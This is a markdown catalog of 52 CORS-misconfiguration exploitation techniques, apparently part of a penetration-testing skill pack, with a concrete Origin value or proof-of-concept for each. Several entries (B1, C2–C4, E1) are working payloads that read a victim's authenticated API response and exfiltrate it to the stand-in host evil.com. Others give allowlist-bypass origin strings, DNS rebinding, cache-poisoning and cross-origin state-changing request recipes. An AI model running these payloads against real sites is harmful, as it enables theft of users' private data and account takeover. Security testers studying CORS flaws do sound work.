# CORS Technique Catalog (50+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
`Origin`/PoC and when to use it. Grouped §A–§G. Foundation is PortSwigger; advanced
entries draw on HackTricks, PayloadsAllTheThings, James Kettle & Corben Leo / Davide
Danelon research, bounty writeups, and CVEs. In the examples the trusted app is
`target.com` and the attacker host is `evil.com`/`evil.example` — substitute real
values. Replace any data dump with a single masked field in client work. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 7 · §B 6 · §C 7 · §D 16 · §E 6 · §F 6 · §G 4 = **52** distinct
> techniques. Pick by misconfig type (`02`) and verify the accepted origin (`04`).

---

## §A — Detection & reflection primitives

**▸ A1. Arbitrary-origin reflection probe ★.** Resend an authenticated request with a
junk origin; if ACAO echoes it, reflection is confirmed.
```http
Origin: https://evil.example   → look for  Access-Control-Allow-Origin: https://evil.example
```

**▸ A2. Credentials-flag check ★.** On any ACAO hit, confirm `Access-Control-Allow-
Credentials: true` — the difference between info-leak and account takeover.
```
grep response for:  Access-Control-Allow-Credentials: true
```

**▸ A3. Always-send-Origin detection.** Many servers emit CORS headers *only* when an
`Origin` is present — baseline requests hide the bug. Add an `Origin` to every probe.
```
curl -s -I https://api.target.com/me                      # no CORS headers
curl -s -I -H 'Origin: https://evil.example' .../me       # headers appear
```

**▸ A4. Pre-flight map (OPTIONS).** Fire a preflight to read allowed methods/headers and
whether the origin is approved for non-simple requests.
```http
OPTIONS /api/account HTTP/2
Origin: https://evil.example
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type
```

**▸ A5. Wildcard probe.** Request with no/odd origin; `ACAO: *` means public-read (gate
on `ACAC` and data sensitivity — see `02` §4).
```
Access-Control-Allow-Origin: *    (+ no ACAC ⇒ unauth read only)
```

**▸ A6. `null`-origin probe.** Send `Origin: null`; `ACAO: null` back ⇒ forgeable trust
(§C).
```http
Origin: null   →   Access-Control-Allow-Origin: null
```

**▸ A7. Vary/cache probe.** A reflected ACAO served without `Vary: Origin` behind a CDN
is a cache-poisoning candidate (`05` §5).
```
Access-Control-Allow-Origin: https://evil.example   (and NO "Vary: Origin")
```

---

## §B — Reflection & allowlist-reflection misconfigurations

**▸ B1. Reflected origin + `ACAC:true` (full credentialed read) ★.** The flagship.
Attacker page reads the victim's authenticated response.
```js
fetch('https://api.target.com/me',{credentials:'include'}).then(r=>r.text()).then(x=>
  fetch('https://evil.com/log?d='+encodeURIComponent(x)));
```

**▸ B2. Reflected origin, no credentials.** Read only *unauthenticated* content — still
valuable for pre-auth secrets / public-but-sensitive endpoints.
```js
fetch('https://api.target.com/public-config').then(r=>r.text())  // no credentials:'include'
```

**▸ B3. Wildcard on sensitive/unauth data.** `ACAO:*` endpoint that serves secrets
without a session (debug, config, internal docs). Read directly.
```js
fetch('https://api.target.com/debug/env').then(r=>r.text())
```

**▸ B4. Multi-origin / comma reflection.** Buggy servers echo two origins or a
comma-joined value; some browsers accept the first. Send your origin first.
```http
Origin: https://evil.com, https://target.com      # test server echo behavior
```

**▸ B5. Expose-Headers secret read.** `Access-Control-Expose-Headers` names a header
carrying a token; read it after a credentialed request.
```js
fetch(u,{credentials:'include'}).then(r=>r.headers.get('x-reset-token'))
```

**▸ B6. Method/header over-permissive reach.** Broad `ACAM`/`ACAH` (e.g. echoes
`Access-Control-Request-Headers`) lets a preflighted `PUT`/custom-header endpoint be
called cross-origin.
```http
OPTIONS ... Access-Control-Request-Headers: x-api-version   → echoed in ACAH
```

---

## §C — `null`-origin trust & production methods

**▸ C1. Trusted-`null` detection → exploit path ★.** `ACAO: null` + `ACAC:true` is
fully exploitable because `null` is forgeable (C2–C7).

**▸ C2. Sandboxed-iframe `srcdoc` → `null` ★.** A `sandbox="allow-scripts"` iframe has a
`null` origin; run the credentialed fetch inside it.
```html
<iframe sandbox="allow-scripts" srcdoc="
<script>fetch('https://api.target.com/me',{credentials:'include'})
 .then(r=>r.text()).then(d=>fetch('https://evil.com/log?d='+btoa(d)))</script>"></iframe>
```

**▸ C3. `data:` URL iframe → `null`.** A document loaded from `data:` has origin `null`.
```html
<iframe src="data:text/html,<script>fetch('https://api.target.com/me',{credentials:'include'}).then(r=>r.text()).then(d=>navigator.sendBeacon('https://evil.com/l',d))</script>"></iframe>
```

**▸ C4. Sandboxed iframe + nested `data:` (PortSwigger variant).** `sandbox="allow-scripts
allow-top-navigation allow-forms"` with a `data:` child — the classic lab payload.
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
 src="data:text/html,<script>var r=new XMLHttpRequest();r.withCredentials=true;r.open('GET','https://api.target.com/me');r.onload=()=>location='https://evil.com/l?d='+btoa(r.responseText);r.send()</script>"></iframe>
```

**▸ C5. Cross-origin redirect → `null`.** A request that bounces through a cross-site
redirect can arrive with `Origin: null`; chain an open redirect or your own 302 that
re-POSTs.
```
POST http://evil.com/r  →  302 Location: https://api.target.com/me   (origin may serialize to null)
```

**▸ C6. `file://` local document → `null`.** A page opened from disk (docs, exported
reports, Electron file loads) sends `Origin: null`. Useful for desktop/Electron targets.
```
file:///C:/Users/‹v›/report.html  → fetch(... ) runs as origin null
```

**▸ C7. `blob:` / privilege-reduced context.** Blob-URL and certain reduced-privilege
documents also yield `null`; fallback when `data:`/sandbox is filtered.
```js
const b=URL.createObjectURL(new Blob(['<script>…</script>'],{type:'text/html'}));
// load b in an iframe → origin may be null depending on context
```

---

## §D — Origin-parser / regex / allowlist bypass permutations

Full payload detail and browser-tolerance notes in `04-origin-validation-bypass.md`.

**▸ D1. Suffix / `endsWith` bypass ★.** Check: "does origin end with `target.com`?"
Register a domain that literally ends with it.
```
https://nottarget.com      https://eviltarget.com      https://attacker-target.com
```

**▸ D2. Prefix / `startsWith` bypass ★.** Check: "does origin start with
`https://target.com`?" Put it as a prefix label of your domain.
```
https://target.com.evil.com      https://target.com.evil.com:443
```

**▸ D3. Substring / `includes`/`indexOf` bypass ★.** Check: "does origin contain
`target.com`?" — any position works.
```
https://target.com.evil.com      https://eviltarget.com      https://evil.com.target.com.evil.com
```

**▸ D4. Unanchored regex (no `^`…`$`) ★.** Pattern `target\.com` matches anywhere in the
origin. (Sanic-CORS CVE-2026-37737: `re.match` with no end anchor.)
```
https://target.com.evil.com      https://evil.com/target.com (host part still your domain)
```

**▸ D5. Unescaped-dot regex ★.** Pattern writes `.` literally (`api.target.com`); `.`
matches *any* char, so register a sibling where a letter replaces the dot.
```
regex api.target.com  →  https://apiXtarget.com  (register apixtarget.com)
```

**▸ D6. Missing start-anchor only (`target\.com$`).** Anything may precede.
```
https://nottarget.com      https://evil-target.com
```

**▸ D7. Missing end-anchor only (`^https://target\.com`).** Anything may follow.
```
https://target.com.evil.com      https://target.com.evil.com
```

**▸ D8. Trailing-dot FQDN.** `target.com.` resolves the same but many allowlists don't
match it; conversely some servers *accept* it and the browser still treats it as same
site — test both directions.
```
https://target.com.      https://sub.target.com.
```

**▸ D9. Scheme confusion / http downgrade ★.** Allowlist stored host-only; it reflects
`http://target.com`. Enables the TLS-break MITM chain (`02` §9).
```
http://target.com      http://sub.target.com      ftp://target.com (rarely)
```

**▸ D10. Port confusion.** Check ignores/omits the port, or matches hostname substring
regardless of port.
```
https://target.com:1337      https://target.com:0      https://target.com:evil   (invalid but tests parser)
```

**▸ D11. Userinfo `@` bypass ★.** Naive host extraction reads text before `@` or splits
wrong; real host is `evil.com`.
```
https://target.com@evil.com      https://evil.com\@target.com      https://target.com%40evil.com
```

**▸ D12. Browser-tolerated special-char host ★.** Browsers send certain non-alnum chars
in the hostname; a sibling of your wildcard-DNS domain passes a weak suffix check.
Chars seen: `_ - { } ` | ^ % @ ! $ & ' ( ) * + , ; ~`. Backtick/most = **Safari**;
underscore works in **Chrome+Firefox+Safari**; Danelon showed a subset works beyond
Safari. Needs `*.evil.com` wildcard DNS.
```
https://target.com%60.evil.com   (backtick, Safari)   https://target.com_.evil.com (underscore, broad)
https://target.com%21.evil.com   (! )                 https://target.com%7b.evil.com ( { )
```

**▸ D13. Subdomain-wildcard trust → attacker subdomain.** `*.target.com` reflected: any
subdomain is trusted, so chain a takeover/XSS (§E) or a trusted dev subdomain.
```
https://‹anything›.target.com      (then control it via E1/E2)
```

**▸ D14. IP-vs-host / localhost confusion.** Allowlist trusts `127.0.0.1`/`localhost`/a
private IP; reach it via rebinding or a matching host (`05` §4).
```
http://localhost      http://127.0.0.1      http://[::1]      http://0.0.0.0
```

**▸ D15. IDN / punycode homograph.** Register an internationalized look-alike; its
punycode/Unicode form may slip a naive comparison.
```
https://tаrget.com (Cyrillic а)  →  xn--trget-...   test both forms
```

**▸ D16. Control-char / newline origin split.** Inject `%00`/`%0d%0a`/`%0b` to split or
truncate the origin in a buggy parser (also appears in the special-char set).
```
https://target.com%0b.evil.com      https://target.com%00.evil.com
```

---

## §E — Trust-relationship exploitation & chaining

**▸ E1. XSS on a trusted subdomain → CORS read ★.** Allowlist is correct (`*.target.com`);
run the credentialed fetch from an XSS on any trusted subdomain.
```
https://vuln-sub.target.com/?q=<script>fetch('https://api.target.com/me',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://evil.com/l?d='+btoa(d)))</script>
```

**▸ E2. Subdomain takeover → trusted attacker origin ★.** Claim a dangling-DNS subdomain;
host the PoC on `takenover.target.com`, which the API trusts.
```
CNAME points to deprovisioned bucket → register it → serve /poc from takenover.target.com
```

**▸ E3. Partner / third-party platform trust.** Allowlist trusts a platform you can
publish on; host the PoC there.
```
https://‹you›.github.io/poc   *.codepen.io   *.stackblitz.com   *.vercel.app   *.ngrok-free.app
```

**▸ E4. Trusted insecure (http) origin → MITM inject (TLS break) ★.** Network attacker
serves a page on the trusted `http://sub.target.com`; that page reads the HTTPS API.
```
victim HTTP req → MITM 302 to http://sub.target.com → inject CORS PoC → read https://api.target.com
```

**▸ E5. Trusted dev/staging origin.** `localhost:3000`, `*.staging.target.com`,
`*.test.target.com` trusted in prod; reach via local service, rebinding, or a staged
subdomain you can influence.
```
http://localhost:3000     https://pr-123.staging.target.com
```

**▸ E6. Sibling-app / shared-parent trust.** Two apps under one parent trust each other's
origins; an injection/open surface in the *weaker* app reaches the stronger API.
```
https://marketing.target.com (loose) trusted by api.target.com (sensitive)
```

---

## §F — Network, internal & cache techniques

**▸ F1. Internal-API read via victim browser ★.** `ACAO:*` (no creds) on an intranet /
private-IP / `localhost` service; a victim inside the network proxies the read for you.
```js
fetch('http://intranet.target.local/admin/export').then(r=>r.text()).then(send)
```

**▸ F2. DNS rebinding to defeat Origin/Host checks ★.** Serve a hostname whose DNS flips
from your IP to the target's private IP after the page loads; the page is same-origin
to the (rebound) target and reads it, sidestepping origin allowlists entirely.
```
attacker.com → TTL 0 → first resolves to attacker IP, then rebinds to 127.0.0.1/internal
```

**▸ F3. ACAO cache poisoning (no `Vary: Origin`) ★.** Reflected ACAO cached by URL only;
prime the cache so the stored response carries a useful ACAO (or a paired reflected
value) served to others (`05` §5).
```http
GET /api/data   Origin: https://evil.com     → cached:  ACAO: https://evil.com  (served to all)
```

**▸ F4. Preflight-cache (`Access-Control-Max-Age`) abuse.** A long-cached permissive
preflight means later requests skip re-approval — widen reach once approved.
```
Access-Control-Max-Age: 86400   → one OK preflight authorizes a day of real requests
```

**▸ F5. Simple-request side effect (no preflight) ★.** A state-changing GET/POST
(`text/plain`/form) runs without preflight and *with cookies* even if ACAO blocks the
read — CSRF-grade impact through a CORS endpoint.
```js
fetch('https://api.target.com/settings',{method:'POST',credentials:'include',
 headers:{'Content-Type':'text/plain'},body:'notify=off'});   // read blocked, write lands
```

**▸ F6. Cache-key / parameter-cloaking ACAO leak.** Force a cacheable variant (unkeyed
param, extension) that still reflects your origin, then serve it to a victim-origin
context. Pair with web-cache-deception tooling.
```
GET /api/data;.css?cb=1   Origin: https://evil.com   → cached reflected ACAO on a "static" path
```

---

## §G — Advanced & edge variants

**▸ G1. ACAC without ACAO reflection (statically allowlisted origin you can occupy).**
Server emits `ACAC:true` with a fixed trusted ACAO; occupy that origin via §E (XSS,
takeover, partner) rather than reflecting.

**▸ G2. Reflected ACAO only on error/edge responses.** Some apps reflect origin on 4xx/5xx
or on a specific sub-path only — fuzz status/paths, not just the happy path.
```
GET /api/me?x[]=1   → 500 with reflected ACAO even though 200 is locked down
```

**▸ G3. Non-idempotent credentialed read chain.** Read a page to lift a CSRF token, then
fire the state-change with it — CORS read + token = CSRF-proof action (`05` §2).

**▸ G4. WebSocket cross-origin (CSWSH) adjacency.** If the data endpoint is a WebSocket,
`Origin` is checked only if the server bothers; a missing check = cross-site WebSocket
hijacking — related class, read the `csrf`/websocket material.
```js
var ws=new WebSocket('wss://api.target.com/stream'); ws.onmessage=e=>send(e.data);
```

---

## Choosing fast

- ACAO reflects your origin? → §B1 (+`ACAC` from A2); grab a PoC in `06`.
- `ACAO: null`? → §C; sandboxed-iframe (C2) is the default.
- Fixed/trusted origin only, no reflection? → try the allowlist permutations §D, then
  chain §E (XSS/takeover/partner) if the check is sound.
- `ACAO:*` no creds? → §F1 (internal) or §B3 (sensitive public).
- Network-position or `localhost` target? → §F1/§F2 (rebinding).
- Behind a CDN with no `Vary: Origin`? → §F3 cache poisoning.
- Confirmed and want to scale? → `07-methodology-and-tools.md`.
